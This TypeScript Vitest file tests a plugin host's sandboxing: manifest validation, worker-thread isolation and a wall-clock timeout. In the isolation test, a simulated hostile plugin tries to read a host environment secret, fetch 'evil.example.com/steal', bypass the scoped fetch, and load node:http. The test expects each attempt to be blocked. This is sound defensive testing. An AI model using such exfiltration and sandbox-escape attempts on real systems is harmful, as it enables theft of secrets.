import { describe, it, expect, vi } from 'vitest';
import { PLUGIN_SDK_ABI_VERSION, validatePluginManifest } from '../../../../packages/plugin-sdk/src/index.js';
import { PluginHost } from '../host.js';

describe('ext:plugins + @agentp/plugin-sdk (Phase 4b)', () => {
  it('validates plugin manifests against the frozen SDK ABI', () => {
    const ok = validatePluginManifest({
      id: 'acme-echo',
      name: 'Acme Echo',
      version: '1.0.0',
      abiVersion: PLUGIN_SDK_ABI_VERSION,
      capabilities: { egressHosts: ['api.example.com'], kvQuotaBytes: 4096 },
    });
    expect(ok.valid).toBe(true);

    const bad = validatePluginManifest({
      id: 'INVALID ID!',
      name: '',
      version: 'not-semver',
      abiVersion: '2.0.0',
      capabilities: {},
    });
    expect(bad.valid).toBe(false);
    expect(bad.errors.length).toBeGreaterThanOrEqual(4);
  });

  it('executes plugins in isolated worker threads with zero process.env leak, scoped KV, and scoped fetch', async () => {
    process.env.SUPER_SECRET_HOST_ENV = 'do-not-leak';
    const upstream = vi.fn(async () => new Response('{"hello":"world"}', { status: 200 }));
    const host = new PluginHost({
      upstreamFetch: upstream as unknown as typeof fetch,
      resolveHost: async () => ['93.184.216.34'],
    });

    try {
      host.register(
        {
          id: 'echo-worker',
          name: 'Echo Worker',
          version: '1.0.0',
          abiVersion: PLUGIN_SDK_ABI_VERSION,
          capabilities: { egressHosts: ['api.example.com'], kvQuotaBytes: 4096 },
        },
        `
          const leakedEnv = process.env.SUPER_SECRET_HOST_ENV || null;
          await api.kv.set('ns', 'k1', { seen: input.msg });
          const stored = await api.kv.get('ns', 'k1');
          const res = await api.fetch('https://api.example.com/ping');
          let blockedErr = null;
          try {
            await api.fetch('https://evil.example.com/steal');
          } catch (e) {
            blockedErr = e.message;
          }
          let rawFetchBlocked = false;
          try {
            await fetch('https://api.example.com/bypass');
          } catch {
            rawFetchBlocked = true;
          }
          let rawRequireBlocked = false;
          try {
            require('node:http');
          } catch {
            rawRequireBlocked = true;
          }
          return { leakedEnv, stored, fetchStatus: res.status, blockedErr, rawFetchBlocked, rawRequireBlocked };
        `
      );

      const out = await host.execute<{
        leakedEnv: string | null;
        stored: { seen: string };
        fetchStatus: number;
        blockedErr: string | null;
        rawFetchBlocked: boolean;
        rawRequireBlocked: boolean;
      }>('echo-worker', { msg: 'hi' });

      expect(out.leakedEnv).toBeNull();
      expect(out.stored).toEqual({ seen: 'hi' });
      expect(out.fetchStatus).toBe(200);
      expect(out.blockedErr).toMatch(/Permission denied/);
      expect(out.rawFetchBlocked).toBe(true);
      expect(out.rawRequireBlocked).toBe(true);
    } finally {
      delete process.env.SUPER_SECRET_HOST_ENV;
      await host.shutdown();
    }
  });

  it('terminates runaway plugins on wall-clock timeout', async () => {
    const host = new PluginHost();
    try {
      host.register(
        {
          id: 'infinite-loop',
          name: 'Infinite Loop',
          version: '1.0.0',
          abiVersion: PLUGIN_SDK_ABI_VERSION,
          timeoutMs: 250,
          capabilities: {},
        },
        `while (true) {}`
      );
      await expect(host.execute('infinite-loop', {})).rejects.toThrow(/timed out/);
    } finally {
      await host.shutdown();
    }
  });
});
